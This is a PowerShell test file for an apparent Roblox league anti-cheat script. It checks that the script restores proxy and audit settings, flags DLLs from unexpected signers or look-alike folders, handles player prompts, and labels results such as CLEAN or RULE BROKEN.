    if ($global:NetshExit -eq 0) { if ($args -contains 'set') { $global:Reg = [System.Text.Encoding]::ASCII.GetBytes('xx127.0.0.1:1') } else { $global:Reg = $null } } }
T executed proxy 'an unreadable setting is never changed' { Set-FakeProxy ([byte[]](1, 2, 3)) 0 $false; Enable-ProxyLock; $global:Netsh.Count -eq 0 -and -not $global:ProxyChangedByUs }
T executed proxy 'a lock command that fails is not recorded as a change' { Set-FakeProxy $null 1; Enable-ProxyLock; -not $global:ProxyChangedByUs -and -not $global:GuardCtl.ProxyLock }
T executed proxy 'the guard lock is released before the setting is restored' { Set-FakeProxy $null; Enable-ProxyLock; $on = $global:GuardCtl.ProxyLock; $ok = Restore-ProxyBaseline; $on -and $ok -and $global:LockSeen -eq $false -and $null -eq $global:Reg -and -not $global:ProxyChangedByUs }
T executed proxy 'a lock left on by an earlier run is not kept as the player''s own setting' {
    Set-FakeProxy ([Text.Encoding]::ASCII.GetBytes('xx127.0.0.1:1')); [void](Save-ProxyBaseline); $a = $null -eq $global:ProxyBaseline.Bytes
    Set-FakeProxy ([Text.Encoding]::ASCII.GetBytes('xx127.0.0.1:1080')); [void](Save-ProxyBaseline); $a -and $null -ne $global:ProxyBaseline.Bytes }
T executed proxy 'a leftover lock is removed at the start of a run; a real local proxy is left alone' {
    Set-FakeProxy ([Text.Encoding]::ASCII.GetBytes('xx127.0.0.1:1')); Clear-LeftoverProxyLock; $a = $null -eq $global:Reg -and $global:Netsh.Count -eq 1
    Set-FakeProxy ([Text.Encoding]::ASCII.GetBytes('xx127.0.0.1:1080')); Clear-LeftoverProxyLock; $a -and $null -ne $global:Reg -and $global:Netsh.Count -eq 0 }
T executed proxy 'an existing proxy value is put back exactly' { Set-FakeProxy ([byte[]](9, 8, 7)); Enable-ProxyLock; $ok = Restore-ProxyBaseline; $ok -and ($global:Reg -join ',') -eq '9,8,7' }
T executed proxy 'a failed restore says so, stays pending, and cannot end Compliant; a retry works' {
    Set-FakeProxy $null; Enable-ProxyLock; $global:NetshExit = 1; $first = Restore-ProxyBaseline; $pending = $global:ProxyChangedByUs; $o = Outcome
    $global:NetshExit = 0; $second = Restore-ProxyBaseline
    (-not $first) -and $pending -and $o -eq 'INCOMPLETE' -and $second -and -not $global:ProxyChangedByUs -and (Outcome) -eq 'CLEAN' }
T executed proxy 'a write that does not take effect is not reported as restored' { Set-FakeProxy ([byte[]](9, 8, 7)); Enable-ProxyLock; function Set-ItemProperty {}; -not (Restore-ProxyBaseline) }

function Set-FakeAudit([int]$exit) { $global:AuditTouchedByUs = $true; $global:AuditEnabledByUs = $false; $global:AuditSaved = 0; $global:AuditCmdSaved = $null; $global:AuditGuid = '{x}'; $global:AuditExit = $exit; $global:AuditCalls = New-Object System.Collections.ArrayList }
function auditpol { [void]$global:AuditCalls.Add(($args -join ' ')); $global:LASTEXITCODE = $global:AuditExit }
T executed audit 'auditing is put back even when turning it on could not be confirmed' { Set-FakeAudit 0; function Get-ItemProperty { [PSCustomObject]@{} }; $ok = Restore-ProcessAudit; $set = @($global:AuditCalls | Where-Object { $_ -match '^/set' }); $ok -and $set.Count -eq 1 -and $set[0] -match '/success:disable /failure:disable$' -and -not $global:AuditTouchedByUs }
T executed audit 'a failed audit restore is reported and stays pending' { Set-FakeAudit 5; (-not (Restore-ProcessAudit)) -and $global:AuditTouchedByUs -and (Outcome) -eq 'INCOMPLETE' }

T executed tracing 'only a trace session with this run''s own name is started and stopped' {
    $global:Log = New-Object System.Collections.ArrayList; function logman { [void]$global:Log.Add(($args -join ' ')); $global:LASTEXITCODE = 0 }
    $global:AllowEtwTrace = $true; $global:EtwStarted = $false; $t = $env:TEMP; $env:TEMP = $sandbox
    Start-EtwTrace; Stop-EtwTraceQuiet; $env:TEMP = $t
    $global:Log.Count -eq 2 -and $global:Log[0] -like "create trace RecEtw_${PID}_*" -and $global:Log[1] -like "stop $($global:EtwName) -ets" }

T executed stopped 'a stopped run writes a report with the error that cannot read as a pass' {
    function Get-AcFolder { $sandbox }; $global:ScanNotes = New-Object System.Collections.ArrayList; [void]$global:ScanNotes.Add('a note')
    $err = $null; try { throw 'disk exploded' } catch { $err = $_ }
    Get-ChildItem $sandbox -Filter 'RUN-STOPPED-*' | ForEach-Object { Microsoft.PowerShell.Management\Remove-Item $_.FullName }
    Write-StoppedRunReport $err
    $t = Get-Content (@(Get-ChildItem $sandbox -Filter 'RUN-STOPPED-*')[0].FullName) -Raw
    $t -match 'This is not a pass' -and $t -match 'disk exploded' -and $t -match 'a note' -and $t -match 'FINAL OUTCOME: INCOMPLETE' -and $t -notmatch 'FINAL OUTCOME: CLEAN' }
T static stopped 'the main run catches errors and writes the stop report after clean-up' {
    $m = $source.Substring($source.IndexOf('# RUN / MAIN ORCHESTRATION')); $m -match '(?s)\ncatch \{\s*\$global:RunError = \$_' -and $m.IndexOf('Write-StoppedRunReport $global:RunError') -gt $m.IndexOf('Stop-EtwTraceQuiet') }

foreach ($word in 'CANCEL', 'cancel', 'n', 'NO') {
    T executed prompts "'$word' stops at the launcher step" { $global:Answers.Enqueue($word); (Invoke-StrapManualRemoval @('Bloxstrap') @('Bloxstrap')) -eq 'abort' }
}
T executed prompts 'the reinstall starts with Enter (or the word in any case), asks again on anything unclear, and STOP or CANCEL stops it' {
    $yes = @('', '  ', 'REINSTALL', 'reinstall') | ForEach-Object { $w = $_; Confirm-TypedAction 'x' -Reader { $w }.GetNewClosure() }; $no = @('STOP', 'cancel', 'no') | ForEach-Object { $w = $_; Confirm-TypedAction 'x' -Reader { $w }.GetNewClosure() }
    $script:q = 0; $typo = Confirm-TypedAction 'x' -Reader { $script:q++; if ($script:q -lt 3) { 'maybe' } else { '' } }; $asked = $script:q
    $script:q = 0; $never = Confirm-TypedAction 'x' -Reader { $script:q++; 'maybe' }
    @($yes | Where-Object { $_ -ne $true }).Count -eq 0 -and @($yes).Count -eq 4 -and @($no | Where-Object { $_ -ne $false }).Count -eq 0 -and @($no).Count -eq 3 -and $typo -and $asked -eq 3 -and -not $never }
T executed prompts 'with nobody at the keyboard an empty answer never starts the reinstall; keys pressed before the question are thrown away' {
    $script:q = 0; $r = Confirm-TypedAction 'x' -EnterCounts $false -Reader { $script:q++; if ($script:q -lt 4) { '' } else { 'STOP' } }; $c = (Get-Command Confirm-TypedAction).Definition
    -not $r -and $script:q -eq 4 -and $c.Contains('[Console]::IsInputRedirected') -and $c.IndexOf('[Console]::KeyAvailable') -gt 0 -and $c.IndexOf('[Console]::KeyAvailable') -lt $c.IndexOf('Read-Host $prompt') }
T executed review2 'an uncounted display set-up records no pass time, so later monitor events cannot be judged as violations' {
    $global:DisplayLockedAt = $null; function Get-ActiveDisplayCount { 0 }; Assert-SingleDisplay; $null -eq $global:DisplayLockedAt }
T static review2 'an uncounted display set-up leaves the display rule not checked' { $source -match "if \(\`$global:Collectors\.Contains\('Display count at set-up'\)\) \{ \`$global:RuleChecked\.Remove\('Display'\) \}" }
T static review2 'run state is reset before a new run starts' { $source -match '\$global:NormalFinish = \$false; \$global:PackageSealed = \$false; \$global:RunError = \$null; \$global:AbortRun = \$false' }
T static review2 'auditing is restored after the guard stops and before sealing' { $m = $source.Substring($source.IndexOf('# RUN / MAIN ORCHESTRATION')); $a = $m.IndexOf('(-not (Restore-ProcessAudit))'); $a -gt $m.IndexOf('    Stop-SessionGuard' + "`n" + '    Test-RemovableRuns') -and $a -lt $m.IndexOf('    Save-FinalPackage') }
T executed review2 'restoring auditing keeps the records readable for the report' { Set-FakeAudit 0; $global:AuditEnabledByUs = $true; function Get-ItemProperty { [PSCustomObject]@{} }; [void](Restore-ProcessAudit); $global:AuditEnabledByUs }


# ===================== round 3 =====================
Microsoft.PowerShell.Management\Remove-Item function:Get-ChildItem -ErrorAction SilentlyContinue
Import-Assignment '$global:SoftwareClasses'
$sigRbx = { param($p) [PSCustomObject]@{ Status = 'Valid'; Cn = 'Roblox Corporation'; Publisher = 'CN=Roblox Corporation' } }
$sigOther = { param($p) [PSCustomObject]@{ Status = 'Valid'; Cn = 'Some Other Ltd'; Publisher = 'CN=Some Other Ltd' } }
function Judge($path, $sig) { @(Get-ModuleAssessment @([PSCustomObject]@{ Name = 'zz.dll'; Path = $path }) $sig) }
function Flagged($path, $sig) { @(Judge $path $sig | Where-Object Flag).Count -eq 1 }
T executed dll 'Roblox-signed DLL in the real install is expected' { @(Judge 'C:\Users\a\AppData\Local\Roblox\Versions\version-1\zz.dll' $sigRbx).Count -eq 0 }
T executed dll 'other signer in the real install is flagged' { Flagged 'C:\Users\a\AppData\Local\Roblox\Versions\version-1\zz.dll' $sigOther }
T executed dll 'signed DLL in a look-alike roblox folder is flagged' { Flagged 'C:\Users\a\Desktop\roblox\zz.dll' $sigOther }
T executed dll 'a look-alike folder is flagged outside user folders too' { Flagged 'D:\roblox\zz.dll' $sigOther }
T executed dll 'other signer under Program Files\Roblox is flagged' { Flagged 'C:\Program Files (x86)\Roblox\zz.dll' $sigOther }
T executed dll 'signed DLL in Windows\Temp is flagged' { Flagged 'C:\Windows\Temp\zz.dll' $sigOther }
T executed dll 'signed DLL in a writable System32 folder is flagged' { Flagged 'C:\Windows\System32\spool\drivers\color\zz.dll' $sigOther }
T executed dll 'a familiar file name does not clear a DLL in a look-alike folder' { Flagged 'D:\roblox\discord.dll' $sigOther }
T executed dll 'signed System32 DLL is still expected' { @(Judge 'C:\Windows\System32\zz.dll' $sigOther).Count -eq 0 }
foreach ($fn in 'Test-TrustedWindowsPath', 'FTrustedWin') {
    if ($fn -eq 'FTrustedWin') { foreach ($f in @($libTree.EndBlock.Statements | Where-Object { $_ -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $_.Name -eq 'FTrustedWin' })) { . ([scriptblock]::Create($f.Extent.Text)) } }
    T executed winpath "$fn trusts System32 but not writable Windows folders" { (& $fn 'C:\Windows\System32\a.exe') -and (& $fn 'C:\Windows\explorer.exe') -and -not (& $fn 'C:\Windows\Temp\a.exe') -and -not (& $fn 'C:\Windows\Tasks\a.exe') -and -not (& $fn 'C:\Windows\Tracing\a.dll') -and -not (& $fn 'C:\Windows\System32\..\Temp\a.exe') -and -not (& $fn 'C:\Users\a\a.exe') }
}
T executed winpath 'the background process list keeps programs run from Windows\Temp' {
    foreach ($f in @($libTree.EndBlock.Statements | Where-Object { $_ -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $_.Name -in 'FProcs', 'FTrustedWin', 'FWindowsFile', 'FExists' })) { . ([scriptblock]::Create($f.Extent.Text)) }
    function Get-CimInstance { @([PSCustomObject]@{ ProcessId = 500; Name = 'a.exe'; ExecutablePath = 'C:\Windows\Temp\a.exe' }, [PSCustomObject]@{ ProcessId = 501; Name = 'b.exe'; ExecutablePath = 'C:\Windows\System32\b.exe' }) }
    $r = @(FProcs); $r.Count -eq 1 -and $r[0].Name -eq 'a.exe' }
T executed crash 'multi-space text shorter than the limit no longer throws' { (Get-OneLine "a`r`n`r`n      b" 110) -eq 'a b' }
T executed crash 'long text is still cut' { (Get-OneLine ('x' * 500) 180).Length -eq 180 }
T static crash 'no cut is measured on the text from before spaces were collapsed' { $source -notmatch "-replace '\\s\+', ' '\)\.Substring\(0, \[math\]::Min" }
T static history 'scratch-file writes stop quietly inside try' { @([regex]::Matches($source, 'Add-Content -LiteralPath \$global:Hist\.Partial[^\r\n]*-ErrorAction Stop')).Count -eq 2 }
T executed alias 'only what replaces a command of the script is removed and reported; the player''s own aliases stay and everything comes back at the end' {
    $a = $source.IndexOf('$global:UsedCommands = '); $b = $source.LastIndexOf('# ====', $source.IndexOf('# NATIVE HELPERS')); $block = $source.Substring($a, $b - $a)
    $child = Join-Path $sandbox 'alias.ps1'
    Set-Content -LiteralPath $child -Value (@'
Set-Alias zzcheat Get-Date -Scope Global
function global:Get-ChildItem { 'fake' }
Set-Alias Get-CimInstance Get-Date -Scope Global
'@ + "`n" + $block + "`n" + @'
'removed=' + ($global:ShadowRemoved -join '|')
'kept=' + [bool](Test-Path Alias:\zzcheat)
'real=' + [string](Get-Command Get-ChildItem).CommandType + ',' + [string](Test-Path Alias:\Get-CimInstance)
'notes=' + (@($global:ShadowNotes | Where-Object { $_ -notlike 'default value*' }) -join '|')
Restore-PlayerWindow
'back=' + [string](Test-Path Function:\Get-ChildItem) + ',' + [string](Test-Path Alias:\Get-CimInstance)
'@)
    $o = @(& (Join-Path $PSHOME $(if ($PSVersionTable.PSEdition -eq 'Desktop') { 'powershell.exe' } elseif ($env:OS -eq 'Windows_NT') { 'pwsh.exe' } else { 'pwsh' })) -NoProfile -ExecutionPolicy Bypass -File $child) -join "`n"
    $o -match 'removed=[^\n]*function Get-ChildItem' -and $o -match 'removed=[^\n]*alias Get-CimInstance ->' -and $o -notmatch 'removed=[^\n]*zzcheat' -and $o -match 'kept=True' -and $o -match 'real=Cmdlet,False' -and $o -match 'notes=(\n|$)' -and $o -match 'back=True,True' }
T executed upload 'one ZIP holds every file of this run, subfolders included, and no older files' {
    $src = Join-Path $sandbox 'up/AC-FINDINGS'; New-Item -ItemType Directory -Path (Join-Path $src 'history') -Force | Out-Null
    Set-Content (Join-Path $src 'old.txt') 'o'; (Get-Item (Join-Path $src 'old.txt')).LastWriteTime = (Get-Date).AddDays(-2)
    Set-Content (Join-Path $src 'FINDINGS-x.zip') 'z'; Set-Content (Join-Path $src 'history/h.json') 'h'
    $zip = New-UploadZip $src (Join-Path $sandbox 'up')
    $z = [System.IO.Compression.ZipFile]::OpenRead($zip); $n = @($z.Entries | ForEach-Object FullName | Sort-Object) -join ','; $z.Dispose()
    $n -eq 'FINDINGS-x.zip,history/h.json' }
T executed upload 'an empty result is an error, not a success' { $src = Join-Path $sandbox 'empty'; New-Item -ItemType Directory $src -Force | Out-Null; try { New-UploadZip $src $sandbox; $false } catch { $_.Exception.Message -match '(?i)\bno\b.*\bfile|empty|nothing' } }
T static upload 'every tier is told to submit the ZIP and an unlisted recording' { $source -match "Drag it into the ow-submissions channel" -and $source -match 'set it to UNLISTED' -and $source -notmatch 'Staff may ask for it' }
T static tutorial 'the tutorial is gone' { $source -notmatch 'TierTutorial' }

# ===================== round 4 =====================
function Use-Rbx([bool[]]$states) { $global:RbxStates = New-Object System.Collections.Queue; foreach ($x in $states) { $global:RbxStates.Enqueue($x) } }
$rbxStub = 'function Test-GameWindow { $true }; function Test-RobloxRunning([switch]$Fresh) { if ($global:RbxStates.Count -gt 1) { return $global:RbxStates.Dequeue() }; return $global:RbxStates.Peek() }'
T executed roblox 'it does not continue until Roblox is closed' { . ([scriptblock]::Create($rbxStub)); Use-Rbx @($true, $true, $true, $true, $false); $global:Answers.Enqueue(''); $global:Answers.Enqueue(''); Wait-RobloxClosed 'x'; $global:Answers.Count -eq 0 }
T executed roblox 'already closed asks nothing' { . ([scriptblock]::Create($rbxStub)); Use-Rbx @($false); Wait-RobloxClosed 'x'; $true }
T executed roblox 'waiting for the game repeats until it is open' { . ([scriptblock]::Create($rbxStub)); Use-Rbx @($false, $true); $global:Answers.Enqueue(''); $global:Answers.Enqueue(''); Wait-RobloxOpen; $global:Answers.Count -eq 0 }
T executed roblox 'typing SKIP does not get past the open-Roblox wait (no skip exists)' { . ([scriptblock]::Create($rbxStub)); Use-Rbx @($false, $false, $true); $global:Answers.Enqueue('skip'); $global:Answers.Enqueue('SKIP'); $global:Answers.Enqueue(''); Wait-RobloxOpen; ($global:Answers.Count -eq 0) -and -not $global:Collectors.Contains('Roblox open at match start') }
T static roblox 'the SKIP wording is gone from the script' { $source -notmatch "player typed SKIP" -and $source -notmatch 'type SKIP and tell staff' }
T executed steps 'an open tool shown long enough is confirmed without extra prompts' { function Get-Process { 1 }; Test-ViewerStep 'T' 'x' (Get-Date).AddSeconds(-20) }
T executed steps 'a missing tool gets one reminder, is recorded and does not block' { function Get-Process {}; $global:Answers.Enqueue(''); $r = Test-ViewerStep 'T' 'x' (Get-Date).AddSeconds(-20); -not $r -and $global:Answers.Count -eq 0 -and ($global:TestNotes -join ' ') -match 'not confirmed' }
$roots = @('C:\Users\a\AppData\Local\Roblox\Versions')
T executed link 'official play link is accepted' { (Get-RobloxLinkProblem '"C:\Users\a\AppData\Local\Roblox\Versions\version-1\RobloxPlayerBeta.exe" %1' $roots) -eq '' }
T executed link 'an unnamed launcher is rejected' { (Get-RobloxLinkProblem '"C:\Users\a\AppData\Local\NewStrap\NewStrap.exe" -player "%1"' $roots) -ne '' }
T executed link 'a copy named like Roblox elsewhere is rejected' { (Get-RobloxLinkProblem '"D:\x\RobloxPlayerBeta.exe" %1' $roots) -ne '' }
T executed link 'no play link is not treated as a launcher' { (Get-RobloxLinkProblem '' $roots) -eq '' }
T executed usb 'a signed DLL from a removable drive is flagged' { $global:SamplerCtx = @{ Removable = @{ E = 1 } }; Flagged 'E:\tools\zz.dll' $sigOther }
T executed usb 'the same DLL on a fixed drive is not flagged' { $global:SamplerCtx = @{ Removable = @{} }; -not (Flagged 'E:\tools\zz.dll' $sigOther) }
T static flow 'game checks run before Roblox is closed, and the rest after' { $m = $source.Substring($source.IndexOf('# RUN / MAIN ORCHESTRATION')); $a = $m.IndexOf("Invoke-AllScans 'END-OF-MATCH'"); $b = $m.IndexOf("Wait-RobloxClosed 'The game checks"); $c = $m.IndexOf('Invoke-DeferredScans'); $a -gt 0 -and $b -gt $a -and $c -gt $b }
T static flow 'the core isolation step is part of the set-up only, and the proxy step is not repeated' { @([regex]::Matches($source, '(?m)^\s*Step-CoreIsolation\s*$')).Count -eq 1 -and $source -match 'if \(-not \$Repeat\) \{ Step-ProxyLock \}' }

# ===================== round 5 =====================
T executed store 'no Store package passes' { function Get-AppxPackage {}; Assert-NoStoreRoblox }
T executed store 'a Store package blocks after three checks' { function Get-AppxPackage { [PSCustomObject]@{ PackageFullName = 'x' } }; $global:Answers.Enqueue(''); $global:Answers.Enqueue(''); -not (Assert-NoStoreRoblox) }
T executed store 'a check that errors is recorded, not silently passed' { function Get-AppxPackage { throw 'no' }; [void](Assert-NoStoreRoblox); $global:Collectors.Contains('Microsoft Store Roblox check') }
T executed restart 'the same game at the end is fine' { function Get-RobloxPids { 10 }; $global:RunMustRestart = $false; (Test-SameRobloxSession @(10)) -and -not $global:RunMustRestart }
T executed restart 'a reopened game means restart' { function Get-RobloxPids { 11 }; $global:RunMustRestart = $false; -not (Test-SameRobloxSession @(10)) -and $global:RunMustRestart }
T executed restart 'a closed game means restart' { function Get-RobloxPids {}; $global:RunMustRestart = $false; -not (Test-SameRobloxSession @(10)) -and $global:RunMustRestart }
T static restart 'tier 3 is told to submit screen and phone recordings' { $source -match 'BOTH recordings \(screen AND phone\)' }

# ===================== round 6 =====================
function Drv($pub, $path = 'C:\Windows\System32\drivers\a.sys', $signed = 'Valid') { [PSCustomObject]@{ Publisher = $pub; Path = $path; Signed = $signed } }
T executed vendor 'a signed Logitech driver in the driver folder is known' { Test-KnownVendorDriver (Drv 'CN=Logitech, O=Logitech') }
T executed vendor 'unsigned, odd folder, other signer and compatibility-publisher drivers are not' { -not (Test-KnownVendorDriver (Drv 'CN=Logitech' 'C:\Windows\System32\drivers\a.sys' 'NotSigned')) -and -not (Test-KnownVendorDriver (Drv 'CN=Logitech' 'C:\Users\a\a.sys')) -and -not (Test-KnownVendorDriver (Drv 'CN=Logitech Cheats Ltd')) -and -not (Test-KnownVendorDriver (Drv 'CN=Microsoft Windows Hardware Compatibility Publisher')) }
T executed drivers 'the staff list leaves out only Microsoft-signed running drivers' {
    function Get-ShaIfSmall { 'h' }
    $d = @([PSCustomObject]@{ Name = 'ms'; State = 'Running'; PathName = 'C:\a\ms.sys' }, [PSCustomObject]@{ Name = 'other'; State = 'Running'; PathName = 'C:\a\o.sys' }, [PSCustomObject]@{ Name = 'off'; State = 'Stopped'; PathName = 'C:\a\off.sys' })
    $r = @(Get-NonMicrosoftDrivers $d { param($p) [PSCustomObject]@{ Status = 'Valid'; Cn = $(if ($p -match 'ms\.sys') { 'Microsoft Windows' } else { 'Acme' }) } })
    $r.Count -eq 1 -and $r[0].Name -eq 'other' }
T static l2 'game memory read at match end is removed from the later queue' { $source -match "DeferredScanSteps\.Remove\('Scan-RobloxMemory'\)" }
T static recording 'the player confirms recording was on before the command' { $source -match 'Was the recording on when you typed the command' }

T executed l2 'Tier 2 steps: set-up has the proxy lock and join; match end repeats neither and uses the desktop check' {
    $log = New-Object System.Collections.ArrayList
    foreach ($n in 'TrayIcons','Autoruns','DeviceManager','UAC','RegeditExclusions','Folders','CoreIsolation','Hotkeys','UnnecessarySoftwareCheck','ProxyLock','JoinGame','DesktopCheck') { Set-Item "function:local:Step-$n" ([scriptblock]::Create("[void]`$log.Add('$n')")) }
    $tier = '2'; Invoke-BeforeLaunching; $a = $log -join ','; $log.Clear(); Invoke-BeforeLaunching -Repeat; $b = $log -join ','
    $a -eq 'Autoruns,UAC,RegeditExclusions,Hotkeys,ProxyLock,JoinGame' -and $b -eq 'UAC,RegeditExclusions,DesktopCheck' }
T executed l2 'at match end with Roblox open, memory is read once and the start-of-match postponement is settled' {
    $ran = New-Object System.Collections.ArrayList
    foreach ($n in 'Scan-Processes','Scan-RobloxModules','Scan-RobloxMemory','Scan-RobloxAccess','Scan-Integrity','Scan-Startup','Scan-Network','Scan-Localhost','Scan-Overlays','Scan-Tamper','Scan-Hardware','Scan-RobloxLogs','Scan-Displays','Invoke-Scans') { Set-Item "function:local:$n" ([scriptblock]::Create("[void]`$ran.Add('$n'); 1")) }
    function Get-ActiveScanProfile { 'Gameplay' }
    function Measure-Step($name, $block) { & $block | Out-Null; Set-Collector $name 'Completed' '' }
    $global:FullChecks = $true; $global:Collectors = [ordered]@{}; $global:DeferredScanSteps = New-Object System.Collections.ArrayList
    Invoke-AllScans 'START' | Out-Null; $early = @($ran | Where-Object { $_ -eq 'Scan-RobloxMemory' }).Count
    Invoke-AllScans 'END-OF-MATCH' | Out-Null
    $early -eq 0 -and @($ran | Where-Object { $_ -eq 'Scan-RobloxMemory' }).Count -eq 1 -and $global:DeferredScanSteps -notcontains 'Scan-RobloxMemory' -and $global:Collectors['Scan-RobloxMemory (START)'].State -eq 'Completed' }

# ===================== round 7 =====================
T executed clear 'read-only mode shows no proxy step' { . ([scriptblock]::Create(($top | Where-Object { $_.Name -eq 'Step-ProxyLock' }).Extent.Text)); $global:AllowSystemChanges = $false; $script:sec = 0; function Section { $script:sec++ }; function Enable-ProxyLock { $script:sec += 10 }; Step-ProxyLock; $a = $script:sec; $global:AllowSystemChanges = $true; Step-ProxyLock; $global:AllowSystemChanges = $false; $a -eq 0 -and $script:sec -gt 0 }
T executed clear 'read-only registry step copies the address and writes no registry value' { . ([scriptblock]::Create(($top | Where-Object { $_.Name -eq 'Step-RegeditExclusions-OnCamera' }).Extent.Text)); $global:AllowSystemChanges = $false; $script:clip = ''; $script:wrote = 0; function Set-Clipboard { param($Value) $script:clip = $Value }; function Request-SystemChange { $false }; function Set-ItemProperty { $script:wrote++ }; function Open-ViewerTool {}; function Pause-ForCamera {}; function Test-ViewerStep {}; Step-RegeditExclusions-OnCamera; $r = $script:clip -like '*Windows Defender\Exclusions' -and $script:wrote -eq 0; if ($r) { $true } else { "clip=[$($script:clip)] wrote=$($script:wrote)" } }

# ===================== round 8 =====================
function Verdict($name, $path, $cn, $status = 'Valid') {
    . ([scriptblock]::Create(($top | Where-Object { $_.Name -eq 'Get-ProcVerdict' }).Extent.Text))
    $script:vs = [PSCustomObject]@{ Status = $status; Cn = $cn; Publisher = "CN=$cn" }
    function Get-SigInfo { $script:vs }; function Normalize-Path($p) { $p }
    Get-ProcVerdict $name $path
}
Import-Assignment '$global:CoreWindowsNames'; Import-Assignment '$global:TrustRules'; Import-Assignment '$global:PseudoProcs'
T executed spare 'signed mouse software in its own folder is spared' { (Verdict 'lghub' 'C:\Program Files\LGHUB\lghub.exe' 'Logitech Inc').Spare }
T executed spare 'the same name from a user folder or another signer is not spared and is a mismatch' { $a = Verdict 'lghub' 'C:\Users\a\Downloads\lghub.exe' 'Logitech Inc' 'NotSigned'; $b = Verdict 'lghub' 'C:\Program Files\LGHUB\lghub.exe' 'Acme'; -not $a.Spare -and $a.Mismatch -and -not $b.Spare -and $b.Mismatch }
T executed spare 'a signed Intel driver program is spared, but not from a user folder' { (Verdict 'igfxEM' 'C:\Program Files\Intel\x\igfxEM.exe' 'Intel Corporation').Spare -and -not (Verdict 'igfxEM' 'C:\Users\a\Downloads\igfxEM.exe' 'Intel Corporation').Spare }
T static changes 'the player build makes changes: reinstall is forced' { $source -match '\$global:AllowSystemChanges = \$true' }
T static changes 'cleanup stops no Windows service and leaves impostors running' { $source -notmatch 'Stop-Service -Name \$s\.Name' -and $source -match 'Left running \(Windows service\)' -and $source -match 'not what its name claims' }

# ===================== result labels (CLEAN / SUSPICIOUS / CHEATS FLAGGED / RULE BROKEN / INCOMPLETE) =====================
function New-CheatFlag { [PSCustomObject]@{ Id = 'F-0001'; Class = 'Detected'; Domain = 'V122-Module'; Subject = 'module|x'; Headline = 'Unexpected module in Roblox process'; Conflict = $false; Verification = '' } }
T executed labels 'a confirmed cheat finding is CHEATS FLAGGED' { [void]$global:Flags.Add((New-CheatFlag)); $r = Get-CurrentFinalOutcome; $r.Outcome -eq 'CHEATS FLAGGED' -and -not $r.RulesOnly }
T executed labels 'a two-screen rule break is RULE BROKEN, not CHEATS FLAGGED' { Add-Finding 'RULE' 'Display' 'two displays' 'd'; (Outcome) -eq 'RULE BROKEN' }
T executed labels 'a cheat finding next to a rule break is CHEATS FLAGGED' { Add-Finding 'RULE' 'Display' 'two displays' 'd'; [void]$global:Flags.Add((New-CheatFlag)); (Outcome) -eq 'CHEATS FLAGGED' }
T executed labels 'a rule break outranks INCOMPLETE' { Add-Finding 'RULE' 'Display' 'two displays' 'd'; Set-Collector 'Scan-Tamper' 'Failed' 'boom'; (Outcome) -eq 'RULE BROKEN' }
T executed labels 'a cheat finding outranks INCOMPLETE and the gap is still listed' { [void]$global:Flags.Add((New-CheatFlag)); Set-Collector 'Scan-Tamper' 'Failed' 'boom'; $r = Get-CurrentFinalOutcome; $r.Outcome -eq 'CHEATS FLAGGED' -and $r.Gaps.Count -ge 1 }
T executed labels 'every label has a staff action' { $ok = $true; foreach ($l in 'CLEAN', 'SUSPICIOUS', 'CHEATS FLAGGED', 'RULE BROKEN', 'INCOMPLETE') { if ([string]::IsNullOrWhiteSpace((Get-OutcomeStaffAction $l))) { $ok = $false } }; $ok }
T executed labels 'Tier 1 shows L1: limited checks beside the result' { $global:FullChecks = $false; ([string](@(Get-FinalOutcomeLines))[0]) -match 'L1: limited checks' }
T executed labels 'Tier 2 does not show the L1 note' { $global:FullChecks = $true; ([string](@(Get-FinalOutcomeLines))[0]) -notmatch 'L1' }
T executed labels 'the top of flags.txt is a RESULT block with a staff action' { $t = @(Get-ResultBlockLines); ([string]$t[0]) -match '^ RESULT: COMPLIANT' -and ([string]$t[1]) -match 'Staff action' }
T executed labels 'flags.txt names no flag ID in the RESULT block (the report check reads the first mention of an ID)' { [void]$global:Flags.Add((New-CheatFlag)); $b = @(Get-ResultBlockLines) -join ' '; $b -match 'RESULT: REVIEW REQUIRED \(a confirmed cheating finding\)' -and $b -notmatch 'F-\d{4}' }
T executed labels 'a banner added later goes under the RESULT block, not above it' {
    $w = Join-Path $sandbox 'pkgtop'; New-Item -ItemType Directory $w -Force | Out-Null
    Set-Content (Join-Path $w 'flags.txt') (@(Get-ResultBlockLines) + 'body line'); Add-TopLines (Join-Path $w 'flags.txt') @(' BANNER', '')
    $t = @(Get-Content (Join-Path $w 'flags.txt')); ([string]$t[0]) -like ' RESULT:*' -and ($t -contains ' BANNER') -and ([array]::IndexOf($t, ' BANNER') -gt 0) -and ($t -contains 'body line') }
T executed labels 'the RESULT block at the top of flags.txt is replaced when the result changes' {
    $w = Join-Path $sandbox 'pkgtop2'; New-Item -ItemType Directory $w -Force | Out-Null
    Set-Content (Join-Path $w 'FINAL_OUTCOME.txt') @(Get-FinalOutcomeLines); Set-Content (Join-Path $w 'flags.txt') (@(Get-ResultBlockLines) + 'body line')
    Add-Finding 'RULE' 'Display' 'two displays' 'd'; Update-FinalOutcomeFiles $w
    $t = @(Get-Content (Join-Path $w 'flags.txt')); ([string]$t[0]) -match 'RESULT: REVIEW REQUIRED \(a league rule was broken\)' -and ($t -contains 'body line') -and (@($t | Where-Object { $_ -like ' RESULT:*' }).Count -eq 1) }
T static labels 'the PowerShell window never shows the result: no Show-FinalOutcome and no console print of the outcome' { $source -notmatch 'function Show-FinalOutcome' -and $source -notmatch 'Write-Host[^\r\n]*Get-CurrentFinalOutcome' -and $source -notmatch 'Write-Host[^\r\n]*FINAL OUTCOME' }
T static reinstall 'the installer and the download page are only opened with the player''s own rights' { $f = ($funcAsts | Where-Object Name -eq 'Start-AutoRobloxInstall').Extent.Text; $g = ($funcAsts | Where-Object Name -eq 'Invoke-RobloxReinstall').Extent.Text; $f -match 'Start-AsPlayer -Target \$dl\.Path' -and $f -notmatch 'Start-Process' -and $g -match "Start-AsPlayer -Target 'https://www\.roblox\.com/download'" -and $g -notmatch 'Start-Process' }
T static prompts 'Autoruns download is not a yes/no question' { $source -notmatch 'was not found. Is it installed' }
T static prompts 'the end tells the player to send only the AC-FINDINGS zip' { $source -match 'SEND THIS ONE FILE: the AC-FINDINGS zip' -and $source -match 'Do NOT send the AC-FINDINGS folder' }
T static prompts 'no player-facing text says the player did or did not cheat' { $source -notmatch 'Write-Host[^\r\n]*(does not mean you cheated|not evidence of cheating)' }
T static labels 'the old result wording is gone' { $source -notmatch 'Rule Violation Confirmed' -and $source -notmatch 'Investigation Inconclusive' }
